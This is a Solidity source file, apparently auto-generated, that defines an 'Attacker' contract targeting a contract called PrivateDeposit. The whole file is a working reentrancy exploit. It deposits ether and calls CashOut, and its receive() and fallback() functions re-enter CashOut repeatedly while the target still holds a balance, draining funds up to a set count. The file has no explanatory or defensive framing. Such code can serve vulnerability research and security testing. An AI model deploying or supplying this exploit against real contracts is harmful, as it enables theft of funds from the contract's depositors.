// SPDX-License-Identifier: MIT
// Auto-generated Attacker for PrivateDeposit
// Pattern: standard
pragma solidity ^0.8.20;

interface IPrivateDeposit {
    function Deposit() external payable;
    function CashOut(uint256 amount) external;
    function balances(address) external view returns (uint256);
}

contract PrivateDeposit_Attacker {
    IPrivateDeposit public target;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = IPrivateDeposit(_target);
        maxAttacks = _maxAttacks;
    }

    function deposit() external {
        uint256 amount = address(this).balance;
        require(amount > 0, "no ether to deposit");
        attackAmount = amount;
        attackCount = 0;
        target.Deposit{value: amount}();
    }

    function triggerAttack() external {
        target.CashOut(attackAmount);
    }

    function attack() external payable {
        attackAmount = msg.value;
        attackCount = 0;
        target.Deposit{value: msg.value}();
        target.CashOut(attackAmount);
    }

    receive() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.CashOut(attackAmount);
        }
    }

    fallback() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.CashOut(attackAmount);
        }
    }
}
